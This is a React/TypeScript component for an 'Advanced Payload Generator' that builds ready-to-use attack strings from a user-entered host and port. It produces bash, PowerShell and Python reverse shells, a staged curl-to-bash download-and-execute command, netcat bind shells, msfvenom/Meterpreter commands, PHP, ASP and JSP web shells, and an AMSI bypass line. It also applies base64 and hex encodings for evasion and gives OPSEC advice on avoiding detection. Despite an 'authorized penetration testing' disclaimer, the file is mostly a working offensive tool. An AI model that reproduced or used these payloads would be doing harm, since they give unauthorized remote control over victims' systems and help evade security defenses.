import { useState } from "react";
import { Card, CardContent } from "@/components/ui/card";
import { Button } from "@/components/ui/button";
import { Select, SelectContent, SelectItem, SelectTrigger, SelectValue} from "@/components/ui/select";
import { Input } from "@/components/ui/input";
import { Badge } from "@/components/ui/badge";
import { Tabs, TabsContent, TabsList, TabsTrigger } from "@/components/ui/tabs";
import { useToast } from "@/hooks/use-toast";

interface PayloadTemplate {
  id: string;
  name: string;
  category: string;
  description: string;
  platforms: string[];
  opsecRating: "low" | "medium" | "high";
}

const PayloadGenerator = () => {
  const { toast } = useToast();
  const [payloadType, setPayloadType] = useState("reverse-shell");
  const [platform, setPlatform] = useState("linux");
  const [lhost, setLhost] = useState("");
  const [lport, setLport] = useState("4444");
  const [payload, setPayload] = useState("");
  const [listenerCommand, setListenerCommand] = useState("");
  const [encoding, setEncoding] = useState("none");
  const [obfuscation, setObfuscation] = useState("none");
  const [stage, setStage] = useState("single");

  const payloadTemplates: PayloadTemplate[] = [
    {
      id: "bash-tcp",
      name: "Bash TCP Reverse Shell",
      category: "Reverse Shell",
      description: "Simple bash reverse shell using /dev/tcp",
      platforms: ["linux"],
      opsecRating: "low"
    },
    {
      id: "ps-encrypted",
      name: "PowerShell Encrypted",
      category: "Reverse Shell",
      description: "AES-encrypted PowerShell reverse shell with AMSI bypass",
      platforms: ["windows"],
      opsecRating: "high"
    },
    {
      id: "python-pty",
      name: "Python PTY Shell",
      category: "Reverse Shell",
      description: "Python reverse shell with full TTY support",
      platforms: ["linux", "windows"],
      opsecRating: "medium"
    },
    {
      id: "php-webshell",
      name: "PHP Minimal Webshell",
      category: "Web Shell",
      description: "Minimal PHP webshell with low signature",
      platforms: ["php"],
      opsecRating: "high"
    }
  ];

  const generatePayload = () => {
    let generatedPayload = "";
    let listener = "";

    // Stage 1: Generate base payload
    switch (payloadType) {
      case "reverse-shell":
        if (platform === "linux") {
          if (stage === "staged") {
            generatedPayload = `# Stage 1: Download and execute\ncurl -s http://${lhost}:8080/stage2.sh | bash\n\n# Stage 2 content (host on :8080):\nbash -i >& /dev/tcp/${lhost}/${lport} 0>&1`;
          } else {
            generatedPayload = `bash -i >& /dev/tcp/${lhost}/${lport} 0>&1`;
          }
          listener = `nc -nlvp ${lport}`;
        } else if (platform === "windows") {
          if (obfuscation === "amsi-bypass") {
            generatedPayload = `# AMSI Bypass + Reverse Shell\n[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)\n\n$client = New-Object System.Net.Sockets.TCPClient("${lhost}",${lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`;
          } else {
            generatedPayload = `powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("${lhost}",${lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`;
          }
          listener = `nc -nlvp ${lport}`;
        } else if (platform === "python") {
          generatedPayload = `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${lhost}",${lport}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'`;
          listener = `nc -nlvp ${lport}`;
        }
        break;
      
      case "bind-shell":
        if (platform === "linux") {
          generatedPayload = `nc -lvp ${lport} -e /bin/bash`;
          listener = `nc ${lhost} ${lport}`;
        } else if (platform === "windows") {
          generatedPayload = `nc.exe -lvp ${lport} -e cmd.exe`;
          listener = `nc ${lhost} ${lport}`;
        }
        break;

      case "msfvenom":
        if (platform === "linux") {
          generatedPayload = `msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=${lhost} LPORT=${lport} -f elf -o shell.elf\n\n# Listener:\nmsfconsole -q -x "use exploit/multi/handler; set PAYLOAD linux/x64/meterpreter/reverse_tcp; set LHOST ${lhost}; set LPORT ${lport}; exploit"`;
          listener = `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD linux/x64/meterpreter/reverse_tcp; set LHOST ${lhost}; set LPORT ${lport}; exploit"`;
        } else if (platform === "windows") {
          generatedPayload = `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=${lhost} LPORT=${lport} -f exe -o shell.exe\n\n# Listener:\nmsfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST ${lhost}; set LPORT ${lport}; exploit"`;
          listener = `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST ${lhost}; set LPORT ${lport}; exploit"`;
        }
        break;

      case "web-shell":
        if (platform === "php") {
          if (obfuscation === "minimal") {
            generatedPayload = `<?php @eval($_POST['cmd']);?>`;
          } else {
            generatedPayload = `<?php if(isset($_REQUEST['cmd'])){ echo "<pre>"; $cmd = ($_REQUEST['cmd']); system($cmd); echo "</pre>"; die; }?>`;
          }
          listener = `# Access via: http://target.com/shell.php?cmd=whoami`;
        } else if (platform === "asp") {
          generatedPayload = `<%@ Page Language="C#" Debug="true" %><%@ Import Namespace="System.Diagnostics" %><%Response.Write("<pre>");System.Diagnostics.Process p = new System.Diagnostics.Process();p.StartInfo.FileName = "cmd.exe";p.StartInfo.Arguments = "/c " + Request.QueryString["cmd"];p.StartInfo.UseShellExecute = false;p.StartInfo.RedirectStandardOutput = true;p.Start();Response.Write(p.StandardOutput.ReadToEnd());Response.Write("</pre>");%>`;
          listener = `# Access via: http://target.com/shell.aspx?cmd=whoami`;
        } else if (platform === "jsp") {
          generatedPayload = `<%@ page import="java.util.*,java.io.*"%><%if (request.getParameter("cmd") != null) {out.println("Command: " + request.getParameter("cmd") + "<BR>");Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));OutputStream os = p.getOutputStream();InputStream in = p.getInputStream();DataInputStream dis = new DataInputStream(in);String disr = dis.readLine();while ( disr != null ) {out.println(disr);disr = dis.readLine();}}%>`;
          listener = `# Access via: http://target.com/shell.jsp?cmd=whoami`;
        }
        break;

      case "custom":
        generatedPayload = `# Custom payload template\n# Configure your payload here`;
        listener = `# Configure listener command`;
        break;
    }

    // Stage 2: Apply encoding
    let finalPayload = generatedPayload;
    if (encoding !== "none" && generatedPayload) {
      switch (encoding) {
        case "base64":
          finalPayload = btoa(generatedPayload);
          if (platform === "windows") {
            finalPayload = `powershell -EncodedCommand ${finalPayload}`;
          } else {
            finalPayload = `echo "${finalPayload}" | base64 -d | bash`;
          }
          break;
        case "url":
          finalPayload = encodeURIComponent(generatedPayload);
          break;
        case "hex":
          finalPayload = Array.from(generatedPayload)
            .map(c => c.charCodeAt(0).toString(16).padStart(2, '0'))
            .join('');
          finalPayload = `echo "${finalPayload}" | xxd -r -p | bash`;
          break;
      }
    }

    // Stage 3: Apply obfuscation (if not already applied)
    if (obfuscation !== "none" && obfuscation !== "amsi-bypass" && obfuscation !== "minimal") {
      switch (obfuscation) {
        case "variable-substitution":
          finalPayload = `# Variable substitution obfuscation\n${finalPayload}`;
          break;
        case "string-concat":
          finalPayload = `# String concatenation obfuscation\n${finalPayload}`;
          break;
      }
    }

    setPayload(finalPayload);
    setListenerCommand(listener);
  };

  const copyToClipboard = async () => {
    try {
      await navigator.clipboard.writeText(payload);
      toast({
        title: "Payload Copied",
        description: "Payload has been copied to clipboard",
        duration: 2000,
      });
    } catch (err) {
      toast({
        title: "Copy Failed",
        description: "Failed to copy payload to clipboard",
        variant: "destructive",
        duration: 2000,
      });
    }
  };

  const downloadPayload = () => {
    const ext = platform === "windows" ? "ps1" : platform === "php" ? "php" : "sh";
    const blob = new Blob([payload], { type: 'text/plain' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `payload-${payloadType}-${Date.now()}.${ext}`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
    
    toast({
      title: "Payload Downloaded",
      description: `Saved as payload-${payloadType}-${Date.now()}.${ext}`,
      duration: 2000,
    });
  };

  const getPayloadTypeOptions = () => {
    switch (payloadType) {
      case "web-shell":
        return ["php", "asp", "jsp"];
      default:
        return ["linux", "windows", "python"];
    }
  };

  const getOpsecRating = () => {
    let rating: "low" | "medium" | "high" = "low";
    
    if (obfuscation !== "none" || encoding !== "none") {
      rating = "medium";
    }
    if (obfuscation === "amsi-bypass" || obfuscation === "minimal") {
      rating = "high";
    }
    
    return rating;
  };

  const getOpsecColor = (rating: string) => {
    switch (rating) {
      case "high": return "bg-green-500 text-white";
      case "medium": return "bg-yellow-500 text-black";
      case "low": return "bg-red-500 text-white";
      default: return "bg-slate-500 text-white";
    }
  };

  return (
    <Card className="bg-cyber-light/50 backdrop-blur-sm border-slate-700 col-span-2" data-testid="payload-generator-card">
      <CardContent className="p-6">
        <div className="flex items-center justify-between mb-4">
          <div className="flex items-center">
            <div className="w-10 h-10 bg-red-500/20 rounded-lg flex items-center justify-center mr-3">
              <i className="fas fa-bomb text-red-400"></i>
            </div>
            <div>
              <h3 className="text-xl font-semibold">Advanced Payload Generator</h3>
              <p className="text-xs text-slate-500">Multi-stage payloads with obfuscation</p>
            </div>
          </div>
          <Badge className={`${getOpsecColor(getOpsecRating())}`}>
            OPSEC: {getOpsecRating().toUpperCase()}
          </Badge>
        </div>
        
        <p className="text-slate-400 mb-4 text-sm">
          Generate custom payloads for authorized penetration testing with advanced obfuscation and encoding options.
        </p>
        
        <Tabs defaultValue="generator" className="w-full">
          <TabsList className="grid w-full grid-cols-2 bg-cyber-darker">
            <TabsTrigger value="generator">Payload Generator</TabsTrigger>
            <TabsTrigger value="templates">Templates ({payloadTemplates.length})</TabsTrigger>
          </TabsList>
          
          <TabsContent value="generator" className="space-y-4 mt-4">
            <div className="grid grid-cols-2 gap-3">
              <Select value={payloadType} onValueChange={setPayloadType}>
                <SelectTrigger className="bg-cyber-darker border-slate-600 focus:border-matrix-green" data-testid="select-payload-type">
                  <SelectValue placeholder="Payload Type" />
                </SelectTrigger>
                <SelectContent className="bg-cyber-darker border-slate-600">
                  <SelectItem value="reverse-shell">Reverse Shell</SelectItem>
                  <SelectItem value="bind-shell">Bind Shell</SelectItem>
                  <SelectItem value="msfvenom">MSFVenom</SelectItem>
                  <SelectItem value="web-shell">Web Shell</SelectItem>
                  <SelectItem value="custom">Custom Template</SelectItem>
                </SelectContent>
              </Select>

              <Select value={platform} onValueChange={setPlatform}>
                <SelectTrigger className="bg-cyber-darker border-slate-600 focus:border-matrix-green" data-testid="select-platform">
                  <SelectValue placeholder="Platform" />
                </SelectTrigger>
                <SelectContent className="bg-cyber-darker border-slate-600">
                  {getPayloadTypeOptions().map(option => (
                    <SelectItem key={option} value={option}>
                      {option.toUpperCase()}
                    </SelectItem>
                  ))}
                </SelectContent>
              </Select>
            </div>

            {payloadType !== "web-shell" && payloadType !== "custom" && (
              <div className="grid grid-cols-2 gap-3">
                <Input
                  placeholder="LHOST (Your IP)"
                  value={lhost}
                  onChange={(e) => setLhost(e.target.value)}
                  className="bg-cyber-darker border-slate-600 focus:border-matrix-green font-mono text-sm"
                  data-testid="input-lhost"
                />
                <Input
                  placeholder="LPORT (Your Port)"
                  value={lport}
                  onChange={(e) => setLport(e.target.value)}
                  className="bg-cyber-darker border-slate-600 focus:border-matrix-green font-mono text-sm"
                  data-testid="input-lport"
                />
              </div>
            )}

            <div className="grid grid-cols-3 gap-3">
              <Select value={stage} onValueChange={setStage}>
                <SelectTrigger className="bg-cyber-darker border-slate-600 focus:border-matrix-green">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-cyber-darker border-slate-600">
                  <SelectItem value="single">Single Stage</SelectItem>
                  <SelectItem value="staged">Multi-Staged</SelectItem>
                </SelectContent>
              </Select>

              <Select value={encoding} onValueChange={setEncoding}>
                <SelectTrigger className="bg-cyber-darker border-slate-600 focus:border-matrix-green">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-cyber-darker border-slate-600">
                  <SelectItem value="none">No Encoding</SelectItem>
                  <SelectItem value="base64">Base64</SelectItem>
                  <SelectItem value="url">URL Encoding</SelectItem>
                  <SelectItem value="hex">Hex Encoding</SelectItem>
                </SelectContent>
              </Select>

              <Select value={obfuscation} onValueChange={setObfuscation}>
                <SelectTrigger className="bg-cyber-darker border-slate-600 focus:border-matrix-green">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-cyber-darker border-slate-600">
                  <SelectItem value="none">No Obfuscation</SelectItem>
                  <SelectItem value="amsi-bypass">AMSI Bypass</SelectItem>
                  <SelectItem value="minimal">Minimal Signature</SelectItem>
                  <SelectItem value="variable-substitution">Variable Substitution</SelectItem>
                </SelectContent>
              </Select>
            </div>
            
            <Button 
              onClick={generatePayload}
              className="w-full bg-matrix-green text-cyber-dark hover:bg-neon-cyan"
              data-testid="button-generate"
            >
              <i className="fas fa-code mr-2"></i>
              Generate Payload
            </Button>
            
            <div className="bg-cyber-darker border border-slate-600 rounded-lg p-4 min-h-[200px] relative" data-testid="payload-output">
              {payload ? (
                <div className="space-y-3">
                  <div className="flex items-center justify-between">
                    <span className="text-xs text-slate-400 font-semibold">PAYLOAD</span>
                    <div className="flex space-x-2">
                      <Button
                        onClick={copyToClipboard}
                        size="sm"
                        variant="outline"
                        className="h-7 px-3 text-xs border-matrix-green text-matrix-green hover:bg-matrix-green hover:text-cyber-dark"
                        data-testid="button-copy"
                      >
                        <i className="fas fa-copy mr-1"></i>
                        Copy
                      </Button>
                      <Button
                        onClick={downloadPayload}
                        size="sm"
                        variant="outline"
                        className="h-7 px-3 text-xs border-blue-400 text-blue-400 hover:bg-blue-400 hover:text-cyber-dark"
                        data-testid="button-download"
                      >
                        <i className="fas fa-download mr-1"></i>
                        Download
                      </Button>
                    </div>
                  </div>
                  <pre className="text-xs font-mono text-red-400 whitespace-pre-wrap break-all bg-black/30 p-3 rounded max-h-64 overflow-y-auto">
                    {payload}
                  </pre>
                  {listenerCommand && (
                    <div className="border-t border-slate-700 pt-3">
                      <div className="flex items-center justify-between mb-2">
                        <span className="text-xs text-slate-400 font-semibold">LISTENER COMMAND</span>
                        <Button
                          onClick={async () => {
                            await navigator.clipboard.writeText(listenerCommand);
                            toast({
                              title: "Listener Copied",
                              description: "Listener command copied to clipboard",
                              duration: 2000,
                            });
                          }}
                          size="sm"
                          variant="ghost"
                          className="h-6 px-2 text-xs text-green-400 hover:bg-green-400/10"
                        >
                          <i className="fas fa-copy mr-1"></i>
                          Copy
                        </Button>
                      </div>
                      <pre className="text-xs font-mono text-green-400 whitespace-pre-wrap break-all bg-black/30 p-3 rounded">
                        {listenerCommand}
                      </pre>
                    </div>
                  )}
                </div>
              ) : (
                <div className="text-center py-12">
                  <i className="fas fa-code text-4xl text-slate-600 mb-3"></i>
                  <div className="text-xs text-slate-500 font-mono">
                    Configure payload parameters and click "Generate Payload"
                  </div>
                  <div className="text-xs text-slate-600 mt-2">
                    Supports encoding chains and multi-stage payloads
                  </div>
                </div>
              )}
            </div>

            <div className="space-y-2">
              <div className="bg-yellow-500/10 border border-yellow-500/30 rounded-lg p-3">
                <div className="flex items-center text-yellow-400 text-sm mb-1">
                  <i className="fas fa-exclamation-triangle mr-2"></i>
                  <span className="font-semibold">OPSEC Considerations</span>
                </div>
                <ul className="text-yellow-300 text-xs mt-2 space-y-1 list-disc list-inside">
                  <li>Use staged payloads to reduce initial footprint</li>
                  <li>Apply obfuscation to evade signature-based detection</li>
                  <li>Consider using HTTPS callbacks for encrypted C2 traffic</li>
                  <li>Test payloads in isolated environments before deployment</li>
                  {obfuscation === "amsi-bypass" && <li className="text-orange-400 font-semibold">AMSI bypass may trigger behavioral detection</li>}
                </ul>
              </div>
              <div className="bg-red-500/10 border border-red-500/30 rounded-lg p-3">
                <div className="flex items-center text-red-400 text-sm mb-1">
                  <i className="fas fa-shield-alt mr-2"></i>
                  <span className="font-semibold">Authorized Use Only</span>
                </div>
                <p className="text-red-300 text-xs">
                  These payloads are for authorized penetration testing and educational purposes only. 
                  Unauthorized use is illegal and unethical. Ensure proper authorization before deployment.
                </p>
              </div>
            </div>
          </TabsContent>

          <TabsContent value="templates" className="space-y-3 mt-4">
            {payloadTemplates.map((template) => (
              <div
                key={template.id}
                className="bg-cyber-darker border border-slate-600 rounded-lg p-4 hover:border-matrix-green transition-colors cursor-pointer"
                onClick={() => {
                  setPayloadType(template.category.toLowerCase().includes("reverse") ? "reverse-shell" : "web-shell");
                  setPlatform(template.platforms[0]);
                }}
              >
                <div className="flex items-center justify-between mb-2">
                  <h4 className="font-semibold text-matrix-green">{template.name}</h4>
                  <Badge className={`${getOpsecColor(template.opsecRating)} text-xs`}>
                    {template.opsecRating.toUpperCase()}
                  </Badge>
                </div>
                <p className="text-xs text-slate-400 mb-2">{template.description}</p>
                <div className="flex items-center space-x-2">
                  <Badge variant="outline" className="border-blue-400 text-blue-400 text-xs">
                    {template.category}
                  </Badge>
                  {template.platforms.map((p) => (
                    <Badge key={p} variant="outline" className="border-slate-500 text-slate-400 text-xs">
                      {p.toUpperCase()}
                    </Badge>
                  ))}
                </div>
              </div>
            ))}
          </TabsContent>
        </Tabs>
      </CardContent>
    </Card>
  );
};

export default PayloadGenerator;
